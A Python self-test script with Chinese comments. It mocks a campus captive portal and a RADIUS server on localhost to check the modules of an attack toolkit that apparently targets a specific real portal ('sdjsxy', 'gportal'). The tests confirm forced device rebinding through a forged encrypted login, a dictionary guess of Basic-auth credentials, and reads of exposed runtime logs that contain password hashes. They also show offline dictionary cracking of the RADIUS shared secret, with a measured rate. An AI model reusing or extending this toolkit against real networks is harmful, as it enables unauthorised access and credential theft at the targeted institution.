#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""selftest.py —— 本地模拟服务端，把 v5 每个模块的判定逻辑真跑一遍。

不碰任何真实目标。全部在 127.0.0.1 上模拟：
  · gportal 登录页（带 iv/sign/sta_ip）
  · loginAction → resultCode 124 + 签好的 bindSta URL
  · bindSta → 返回带 form 的确认页 → POST doBind → 绑定成功
  · 8888 的 /files(401 Basic) / /api(401) / 403 应用层 / 403 nginx / 404 应用层
  · composer.json + runtime/log/202612/18.log（验证前缀锁定和日志矩阵）
  · RADIUS UDP：PAP 解密、Accept/Reject、Response-Auth、离线爆破命中

跑法：python3 selftest.py
"""
import binascii
import hashlib
import http.server
import json
import os
import socket
import struct
import sys
import threading
import time
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import bind124
import probe8888
import radius_pap as R

PASS = 0
FAIL = 0


def ok(name, cond, extra=""):
    global PASS, FAIL
    if cond:
        PASS += 1
        print("  [+] PASS  %-52s %s" % (name, extra))
    else:
        FAIL += 1
        print("  [-] FAIL  %-52s %s" % (name, extra))


def hr(t):
    print("\n== %s ==" % t)


# ══════════════════ 模拟 Portal ══════════════════
STATE = {"bound": False, "login_seen": 0, "bind_seen": 0}


class PortalHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype="text/html; charset=utf-8", extra=None):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Set-Cookie", "PHPSESSID=s3lft3st0001; Path=/")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        u = urllib.parse.urlsplit(self.path)
        p, qs = u.path, urllib.parse.parse_qs(u.query)

        # --- 登录页 ---
        if p == "/gportal/web/login":
            ip = (qs.get("wlanuserip") or ["172.25.13.7"])[0]
            html = """<html><body><form method="post" action="/gportal/Web/loginAction">
<input type="hidden" name="sign" value="c2lnbl9zZWxmdGVzdF8xMjM0NTY3ODkw">
<input type="hidden" name="sta_ip" value="%s">
<input type="hidden" name="nas_ip" value="172.25.0.1">
<input type="hidden" name="nas_name" value="sdjsxy">
<input type="hidden" name="iv" value="abcdefgh12345678">
<input type="hidden" name="login_type" value="1">
<input type="hidden" name="account_type" value="2">
<input name="user_account"><input name="user_password" type="password">
</form></body></html>""" % ip
            return self._send(200, html)

        # --- 绑定确认页 ---
        if p == "/Giportal/index.php/Sta/bindSta":
            STATE["bind_seen"] += 1
            tok = (qs.get("token") or [""])[0]
            if not tok:
                return self._send(200, json.dumps({"status": 1, "info": "token missing"}),
                                  "application/json")
            html = """<html><body><p>设备变化，是否重新绑定？</p>
<form method="post" action="/Giportal/index.php/Sta/doBind">
<input type="hidden" name="token" value="%s">
<input type="hidden" name="timestamp" value="%s">
<input type="hidden" name="confirm" value="1">
<input type="submit" value="确定">
</form></body></html>""" % (tok, (qs.get("timestamp") or [""])[0])
            return self._send(200, html)

        # --- 绑定完成 ---
        if p == "/Giportal/index.php/Sta/doBind":
            STATE["bound"] = True
            return self._send(200, json.dumps({"status": 0, "info": "bind ok"}),
                              "application/json")

        # --- 8888 文件服务：401 Basic ---
        if p == "/files" or p == "/files/":
            auth = self.headers.get("Authorization", "")
            if not auth.startswith("Basic "):
                return self._send(401, "auth required", "text/plain",
                                  {"WWW-Authenticate": 'Basic realm="gportal-files"'})
            try:
                dec = binascii.a2b_base64(auth.split(" ", 1)[1]).decode()
            except Exception:
                dec = ""
            if dec == "gportal:gportal":
                return self._send(200, "index of /files: backup.zip gportal.zip",
                                  "text/plain")
            return self._send(401, "bad creds", "text/plain",
                              {"WWW-Authenticate": 'Basic realm="gportal-files"'})

        if p == "/api":
            return self._send(401, json.dumps({"code": 401, "msg": "unauthorized"}),
                              "application/json")

        # --- 应用层 403 ---
        if p in ("/Giportal/index.php/Portal", "/Giportal/index.php/backup"):
            return self._send(403, "error: forbidden", "text/plain")

        # --- nginx 层 403 ---
        if p == "/secret-dir/":
            return self._send(403, "<html><center><h1>403 Forbidden</h1></center>"
                                   "<hr><center>nginx</center></html>")

        # --- 应用层 404 ---
        if p.startswith("/Giportal/index.php/"):
            return self._send(200, "not found!", "text/plain")

        # --- web 根：composer.json ---
        if p == "/gportal/composer.json":
            return self._send(200, '{"name":"topthink/think","require":{"php":">=5.6"}}',
                              "application/json")

        # --- runtime 日志 ---
        if p == "/gportal/runtime/log/202612/18.log":
            body = ("[2026-12-18T10:01:02+08:00] sql: SELECT * FROM gp_user "
                    "WHERE user_account='USER_ACCOUNT' AND user_password='E10ADC3949BA59ABBE56E057F20F883E'\n"
                    "[2026-12-18T10:01:09+08:00] error: GI102 auth fail\n")
            return self._send(200, body, "text/plain")

        # --- PHP 文件被执行为空（存在性 oracle 的对照）---
        if p == "/gportal/application/database.php":
            return self._send(200, "", "text/html")

        return self._send(404, "File not found.", "text/plain")

    def do_POST(self):
        u = urllib.parse.urlsplit(self.path)
        p = u.path
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n).decode("utf-8", "replace") if n else ""
        form = urllib.parse.parse_qs(raw)

        if p == "/gportal/Web/loginAction":
            STATE["login_seen"] += 1
            data = (form.get("data") or [""])[0]
            iv = (form.get("iv") or [""])[0]
            if not data or not iv:
                return self._send(200, json.dumps({"status": 1, "info": "iv为空!"}),
                                  "application/json")
            # 真解密，验证客户端发来的明文结构
            import base64
            from aes_core import decrypt_cbc
            try:
                ct = base64.b64decode(data)
                plain = decrypt_cbc(ct, bind124.KEY, iv.encode()[:16]).rstrip(b"\x00").decode()
            except Exception as e:
                return self._send(200, json.dumps({"status": 1, "info": "解密失败"}),
                                  "application/json")
            got = dict(kv.split("=", 1) for kv in plain.split("&") if "=" in kv)
            acct = urllib.parse.unquote(got.get("user_account", ""))
            pwd = urllib.parse.unquote(got.get("user_password", ""))
            if acct != "USER_ACCOUNT" or pwd != "Zz123456":
                return self._send(200, json.dumps({"status": 0, "data": {
                    "resultCode": 32, "info": "账号或密码错误"}}), "application/json")
            STATE["last_plain"] = plain
            url = ("/Giportal/index.php/Sta/bindSta?token=ABCDEF123456"
                   "&timestamp=%d&sign=deadbeefcafe" % int(time.time()))
            return self._send(200, json.dumps({"status": 0, "data": {
                "resultCode": 124, "resultData": url,
                "info": "设备变化，是否重新绑定？"}}), "application/json")

        if p == "/Giportal/index.php/Sta/doBind":
            STATE["bound"] = True
            return self._send(200, json.dumps({"status": 0, "info": "bind ok"}),
                              "application/json")

        return self._send(404, "not found", "text/plain")


def start_portal():
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), PortalHandler)
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    return srv, srv.server_address[1]


# ══════════════════ 模拟 RADIUS ══════════════════
RSTATE = {"secret": b"sdjsxy_secret", "user": "USER_ACCOUNT", "pwd": "Zz123456",
          "accepts": 0, "rejects": 0}


def rad_decrypt(enc, secret, reqauth):
    out = b""
    prev = reqauth
    for i in range(0, len(enc), 16):
        h = hashlib.md5(secret + prev).digest()
        blk = bytes(a ^ b for a, b in zip(enc[i:i + 16], h))
        out += blk
        prev = enc[i:i + 16]
    return out.rstrip(b"\x00")


def rad_reply(code, ident, reqauth, attrs, secret):
    body = b"".join(attrs)
    length = 20 + len(body)
    auth = hashlib.md5(bytes([code, ident]) + struct.pack("!H", length)
                       + reqauth + body + secret).digest()
    return bytes([code, ident]) + struct.pack("!H", length) + auth + body


def radius_server(sock):
    while True:
        try:
            data, addr = sock.recvfrom(4096)
        except OSError:
            return
        pkt = R.parse_packet(data)
        if not pkt:
            continue
        attrs = dict()
        for t, v in pkt["attrs"]:
            attrs.setdefault(t, v)
        user = attrs.get(R.A_USER_NAME, b"").decode("utf-8", "replace")
        enc_pwd = attrs.get(R.A_USER_PASSWORD, b"")
        pwd = rad_decrypt(enc_pwd, RSTATE["secret"], pkt["auth"]).decode("utf-8", "replace")
        if user == RSTATE["user"] and pwd == RSTATE["pwd"]:
            RSTATE["accepts"] += 1
            out = rad_reply(2, pkt["ident"], pkt["auth"],
                            [R.enc_attr(R.A_REPLY_MESSAGE, "GI000: auth ok")],
                            RSTATE["secret"])
        else:
            RSTATE["rejects"] += 1
            out = rad_reply(3, pkt["ident"], pkt["auth"],
                            [R.enc_attr(R.A_REPLY_MESSAGE, "GI102: auth fail")],
                            RSTATE["secret"])
        sock.sendto(out, addr)


def start_radius():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("127.0.0.1", 0))
    th = threading.Thread(target=radius_server, args=(s,), daemon=True)
    th.start()
    return s, s.getsockname()[1]


# ══════════════════ 测试 ══════════════════
def main():
    print("=" * 78)
    print("v5 自测 —— 全部在 127.0.0.1 上模拟，不碰任何真实目标")
    print("=" * 78)

    srv, port = start_portal()
    base = "http://127.0.0.1:%d" % port

    # ---------- 1. bind124 完整流程 ----------
    hr("1. bind124：登录 → 124 → 绑定 URL → 确认页 → doBind")
    p = bind124.Portal(base, "sdjsxy", delay=0)
    r = p.login("USER_ACCOUNT", "Zz123456")
    ok("登录请求被服务端成功解密（AES/ZeroPadding/字段顺序对）",
       r.get("resultCode") == 124, "resultCode=%s" % r.get("resultCode"))
    ok("124 带出签好的绑定 URL", bool(r.get("resultData")), (r.get("resultData") or "")[:50])

    b = p.follow_bind(r["resultData"], referer=base + p.login_url())
    ok("绑定 URL 返回 HTML 时能自动抠表单并 POST",
       b.get("done") and len(b.get("steps", [])) >= 2,
       "steps=%d" % len(b.get("steps", [])))
    ok("模拟服务端确实被置为已绑定", STATE["bound"] is True)

    # 明文形态核对
    plain = STATE.get("last_plain", "")
    ok("明文里 login_type 出现两次（照实测报文）",
       plain.count("login_type=") == 2, "count=%d" % plain.count("login_type="))
    ok("明文里字段顺序以 sign 开头、user_password 结尾",
       plain.startswith("sign=") and plain.endswith("user_password=Zz123456"))

    # 错误密码分支
    r2 = p.login("USER_ACCOUNT", "wrong")
    ok("错误密码 → resultCode 32（不是 124）", r2.get("resultCode") == 32,
       "resultCode=%s" % r2.get("resultCode"))

    # ---------- 2. probe8888 判定 ----------
    hr("2. probe8888：401/403/404 性质判定")
    pr = probe8888.Probe(base, delay=0)
    st, hdr, raw = pr.req("/files")
    tag, detail = pr.classify(st, hdr, raw)
    ok("401 + WWW-Authenticate: Basic → 401-BASIC", tag == "401-BASIC", detail[:40])

    st, hdr, raw = pr.req("/api")
    tag, _ = pr.classify(st, hdr, raw)
    ok("/api 401 也归为 401-BASIC/其它≠403", tag.startswith("401"), tag)

    st, hdr, raw = pr.req("/Giportal/index.php/Portal")
    tag, _ = pr.classify(st, hdr, raw)
    ok("18B error: forbidden → 403-APP（应用层白名单）", tag == "403-APP", tag)

    st, hdr, raw = pr.req("/secret-dir/")
    tag, _ = pr.classify(st, hdr, raw)
    ok("nginx 403 → 403-NGINX", tag == "403-NGINX", tag)

    st, hdr, raw = pr.req("/Giportal/index.php/nope")
    tag, _ = pr.classify(st, hdr, raw)
    ok("200 + not found! → 404-APP（TP 应用层 404）", tag == "404-APP", tag)

    # Basic 字典能不能真命中
    import base64 as b64
    tok = b64.b64encode(b"gportal:gportal").decode()
    st, hdr, raw = pr.req("/files", headers={"Authorization": "Basic " + tok})
    ok("Basic 字典命中时状态从 401 变成 200", st == 200, "status=%s" % st)

    # ---------- 3. grab_webroot 前缀与日志 ----------
    hr("3. grab_webroot：前缀锁定 / 日志矩阵 / 存在性 oracle")
    g = grab = __import__("grab_webroot").Grab(base, delay=0)
    locked = g.lock_prefix()
    ok("自动锁定前缀为 /gportal", locked and g.prefix == "/gportal", "prefix=%r" % g.prefix)

    g.prefix = "/gportal"
    st, body, hdr = g.get("runtime/log/202612/18.log")
    ok("日志矩阵能读到 runtime/log/202612/18.log", st == 200 and b"gp_user" in body,
       "%dB" % len(body))

    st, body, _ = g.get("application/database.php")
    ok(".php 返回 200 空 → 存在性 oracle 成立", st == 200 and len(body) == 0,
       "%dB" % len(body))

    st, body, _ = g.get("application/__nope.php")
    ok("不存在 .php → 404 对照", st == 404, "status=%s" % st)

    # ---------- 4. RADIUS ----------
    hr("4. radius_pap：PAP 加解密 / Response-Auth / 离线爆破")
    rsock, rport = start_radius()

    # 4.1 PAP 往返
    ra = os.urandom(16)
    enc = R.enc_secret_pwd("Zz123456", b"sdjsxy_secret", ra)
    ok("PAP 加密后被服务端正确解出", rad_decrypt(enc, b"sdjsxy_secret", ra) == b"Zz123456")

    # 4.2 正确 secret → Accept
    attrs = [R.enc_attr(R.A_USER_NAME, "USER_ACCOUNT"),
             R.enc_attr(R.A_ACCT_SESSION_ID, "1"),
             R.enc_attr(R.A_FRAMED_IP, socket.inet_aton("172.25.13.7")),
             R.enc_attr(R.A_USER_PASSWORD, R.enc_secret_pwd("Zz123456", b"sdjsxy_secret", ra))]
    pkt, ra = R.build_request(1, attrs, ra)
    data = R.send_recv("127.0.0.1", rport, pkt, timeout=2)
    p = R.parse_packet(data) if not isinstance(data, str) else None
    ok("正确 secret + 正确密码 → Access-Accept",
       p and p["code"] == 2, p["code_name"] if p else str(data))

    # 4.3 错误 secret → Reject，且文案仍是 GI102
    rq2 = os.urandom(16)
    attrs2 = [R.enc_attr(R.A_USER_NAME, "USER_ACCOUNT"),
              R.enc_attr(R.A_ACCT_SESSION_ID, "1"),
              R.enc_attr(R.A_USER_PASSWORD, R.enc_secret_pwd("Zz123456", b"WRONG", rq2))]
    pkt2, rq2 = R.build_request(2, attrs2, rq2)
    d2 = R.send_recv("127.0.0.1", rport, pkt2, timeout=2)
    p2 = R.parse_packet(d2) if not isinstance(d2, str) else None
    ok("错误 secret → Access-Reject 且是 GI102（证明不可用文案区分）",
       p2 and p2["code"] == 3 and "GI102" in R.reply_msg(p2),
       R.reply_msg(p2)[:40] if p2 else str(d2))

    # 4.4 离线爆破：拿这个回包，用字典把 secret 找出来
    ok("Response-Auth 对正确 secret 校验通过",
       R.verify_response_auth(p2, rq2, b"sdjsxy_secret") is True)
    ok("Response-Auth 对错误 secret 校验失败",
       R.verify_response_auth(p2, rq2, b"nope") is False)

    hit = None
    t0 = time.time()
    for w in R.BUILTIN_SECRETS:
        if R.verify_response_auth(p2, rq2, w.encode()):
            hit = w
            break
    ok("离线字典命中真实 secret（无需再发包）", hit == "sdjsxy_secret", "命中=%r" % hit)

    # 4.5 速度：离线能跑多快
    n = 0
    t1 = time.time()
    while time.time() - t1 < 0.4:
        R.verify_response_auth(p2, rq2, b"candidate%d" % n)
        n += 1
    rate = int(n / (time.time() - t1))
    ok("离线爆破速度（条/秒）", rate > 5000, "%d 条/秒 → 10 万字典约 %.0f 秒"
       % (rate, 100000 / max(rate, 1)))

    # ---------- 汇总 ----------
    print("\n" + "=" * 78)
    print("结果：PASS %d / FAIL %d" % (PASS, FAIL))
    print("=" * 78)
    srv.shutdown()
    rsock.close()
    return 0 if FAIL == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
